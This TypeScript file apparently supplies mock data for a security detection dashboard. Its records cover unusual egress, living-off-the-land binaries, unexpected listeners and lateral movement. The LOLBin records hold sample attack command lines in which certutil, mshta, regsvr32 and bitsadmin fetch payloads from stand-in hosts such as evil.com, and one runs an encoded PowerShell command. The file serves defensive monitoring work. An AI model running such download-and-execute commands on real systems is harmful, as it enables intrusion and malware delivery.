import type { KPIData, UncommonEgressRecord, LOLBinRecord, UnexpectedListenerRecord, LateralMapRecord } from "./types"

export const mockKPIs: KPIData = {
  uncommonEgress: 47,
  lolbinsWithNetwork: 23,
  unexpectedListeners: 12,
  lateralMovement: 8,
}

export const mockUncommonEgress: UncommonEgressRecord[] = [
  {
    hostname: "WORKSTATION-042",
    username: "jsmith",
    process_name: "chrome.exe",
    destination_ip: "8.8.8.8", // Google DNS
    destination_port: 443,
    connection_count: 15,
    first_seen: "2025-01-10T08:23:15Z",
    last_seen: "2025-01-15T14:45:32Z",
  },
  {
    hostname: "LAPTOP-789",
    username: "mjohnson",
    process_name: "firefox.exe",
    destination_ip: "1.1.1.1", // Cloudflare DNS
    destination_port: 8080,
    connection_count: 8,
    first_seen: "2025-01-12T10:15:22Z",
    last_seen: "2025-01-15T16:20:11Z",
  },
  {
    hostname: "DESKTOP-156",
    username: "alee",
    process_name: "python.exe",
    destination_ip: "208.67.222.222", // OpenDNS
    destination_port: 9000,
    connection_count: 42,
    first_seen: "2025-01-08T07:30:45Z",
    last_seen: "2025-01-15T18:12:33Z",
  },
  {
    hostname: "WORKSTATION-091",
    username: "rbrown",
    process_name: "node.exe",
    destination_ip: "13.107.42.14", // Microsoft
    destination_port: 3000,
    connection_count: 5,
    first_seen: "2025-01-14T09:45:18Z",
    last_seen: "2025-01-15T11:30:22Z",
  },
  {
    hostname: "LAPTOP-234",
    username: "kdavis",
    process_name: "curl.exe",
    destination_ip: "151.101.1.140", // Fastly CDN
    destination_port: 443,
    connection_count: 3,
    first_seen: "2025-01-13T13:22:10Z",
    last_seen: "2025-01-15T15:18:44Z",
  },
]

export const mockLOLBins: LOLBinRecord[] = [
  {
    hostname: "SERVER-DC01",
    username: "admin",
    process_name: "certutil.exe",
    command_line: "certutil.exe -urlcache -split -f http://malicious.com/payload.exe",
    destination_ip: "185.220.101.12", // Tor exit node
    destination_port: 80,
    connection_count: 1,
    first_seen: "2025-01-15T03:22:15Z",
    last_seen: "2025-01-15T03:22:15Z",
  },
  {
    hostname: "WORKSTATION-055",
    username: "jdoe",
    process_name: "powershell.exe",
    command_line: "powershell.exe -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
    destination_ip: "104.21.48.84", // Cloudflare
    destination_port: 443,
    connection_count: 7,
    first_seen: "2025-01-14T14:35:22Z",
    last_seen: "2025-01-15T09:12:44Z",
  },
  {
    hostname: "LAPTOP-445",
    username: "sgarcia",
    process_name: "mshta.exe",
    command_line: "mshta.exe http://suspicious-site.com/payload.hta",
    destination_ip: "52.84.150.25", // Amazon CloudFront
    destination_port: 8080,
    connection_count: 2,
    first_seen: "2025-01-15T11:45:33Z",
    last_seen: "2025-01-15T11:47:12Z",
  },
  {
    hostname: "WORKSTATION-123",
    username: "twilson",
    process_name: "regsvr32.exe",
    command_line: "regsvr32.exe /s /n /u /i:http://evil.com/script.sct scrobj.dll",
    destination_ip: "142.250.185.46", // Google
    destination_port: 443,
    connection_count: 1,
    first_seen: "2025-01-15T08:15:44Z",
    last_seen: "2025-01-15T08:15:44Z",
  },
  {
    hostname: "DESKTOP-678",
    username: "mmartinez",
    process_name: "bitsadmin.exe",
    command_line: "bitsadmin.exe /transfer myDownload http://attacker.com/tool.exe C:\\temp\\tool.exe",
    destination_ip: "157.240.22.35", // Facebook/Meta
    destination_port: 80,
    connection_count: 3,
    first_seen: "2025-01-14T16:22:11Z",
    last_seen: "2025-01-15T10:33:55Z",
  },
]

export const mockUnexpectedListeners: UnexpectedListenerRecord[] = [
  {
    hostname: "WORKSTATION-042",
    process_name: "nc.exe",
    local_port: 4444,
    protocol: "TCP",
    first_seen: "2025-01-15T02:15:33Z",
    last_seen: "2025-01-15T18:22:11Z",
  },
  {
    hostname: "SERVER-WEB01",
    process_name: "python.exe",
    local_port: 8888,
    protocol: "TCP",
    first_seen: "2025-01-14T22:45:12Z",
    last_seen: "2025-01-15T19:10:44Z",
  },
  {
    hostname: "LAPTOP-789",
    process_name: "powershell.exe",
    local_port: 5555,
    protocol: "TCP",
    first_seen: "2025-01-15T01:30:22Z",
    last_seen: "2025-01-15T17:45:33Z",
  },
  {
    hostname: "DESKTOP-156",
    process_name: "cmd.exe",
    local_port: 3389,
    protocol: "TCP",
    first_seen: "2025-01-15T05:12:44Z",
    last_seen: "2025-01-15T18:55:22Z",
  },
  {
    hostname: "WORKSTATION-091",
    process_name: "node.exe",
    local_port: 9999,
    protocol: "TCP",
    first_seen: "2025-01-15T03:45:11Z",
    last_seen: "2025-01-15T19:20:33Z",
  },
]

export const mockLateralMap: LateralMapRecord[] = [
  {
    source_hostname: "WORKSTATION-042",
    source_username: "jsmith",
    destination_hostname: "SERVER-DC01",
    destination_ip: "8.8.4.4", // Google DNS
    process_name: "psexec.exe",
    connection_count: 3,
    first_seen: "2025-01-15T08:15:22Z",
    last_seen: "2025-01-15T14:30:11Z",
  },
  {
    source_hostname: "LAPTOP-789",
    source_username: "mjohnson",
    destination_hostname: "SERVER-FILE01",
    destination_ip: "1.0.0.1", // Cloudflare DNS
    process_name: "net.exe",
    connection_count: 5,
    first_seen: "2025-01-15T09:22:33Z",
    last_seen: "2025-01-15T16:45:22Z",
  },
  {
    source_hostname: "SERVER-DC01",
    source_username: "admin",
    destination_hostname: "SERVER-SQL01",
    destination_ip: "208.67.220.220", // OpenDNS
    process_name: "wmic.exe",
    connection_count: 2,
    first_seen: "2025-01-15T10:30:44Z",
    last_seen: "2025-01-15T15:20:11Z",
  },
  {
    source_hostname: "WORKSTATION-091",
    source_username: "rbrown",
    destination_hostname: "WORKSTATION-042",
    destination_ip: "76.223.95.146", // Vercel
    process_name: "powershell.exe",
    connection_count: 7,
    first_seen: "2025-01-15T11:15:22Z",
    last_seen: "2025-01-15T18:10:33Z",
  },
  {
    source_hostname: "DESKTOP-156",
    source_username: "alee",
    destination_hostname: "SERVER-WEB01",
    destination_ip: "140.82.121.4", // GitHub
    process_name: "ssh.exe",
    connection_count: 12,
    first_seen: "2025-01-15T07:45:11Z",
    last_seen: "2025-01-15T19:30:22Z",
  },
]

export const mockLateralGraphData = {
  nodes: [
    { id: "WORKSTATION-042", label: "WORKSTATION-042", type: "source", ip: "76.223.95.146" },
    { id: "LAPTOP-789", label: "LAPTOP-789", type: "source", ip: "1.0.0.1" },
    { id: "SERVER-DC01", label: "SERVER-DC01", type: "destination", ip: "8.8.4.4" },
    { id: "SERVER-FILE01", label: "SERVER-FILE01", type: "destination", ip: "1.0.0.1" },
    { id: "SERVER-SQL01", label: "SERVER-SQL01", type: "destination", ip: "208.67.220.220" },
    { id: "SERVER-WEB01", label: "SERVER-WEB01", type: "destination", ip: "140.82.121.4" },
    { id: "WORKSTATION-091", label: "WORKSTATION-091", type: "source", ip: "13.107.42.14" },
    { id: "DESKTOP-156", label: "DESKTOP-156", type: "source", ip: "151.101.1.140" },
  ],
  edges: [
    { source: "WORKSTATION-042", target: "SERVER-DC01", label: "psexec.exe (3)", weight: 3 },
    { source: "LAPTOP-789", target: "SERVER-FILE01", label: "net.exe (5)", weight: 5 },
    { source: "SERVER-DC01", target: "SERVER-SQL01", label: "wmic.exe (2)", weight: 2 },
    { source: "WORKSTATION-091", target: "WORKSTATION-042", label: "powershell.exe (7)", weight: 7 },
    { source: "DESKTOP-156", target: "SERVER-WEB01", label: "ssh.exe (12)", weight: 12 },
  ],
}
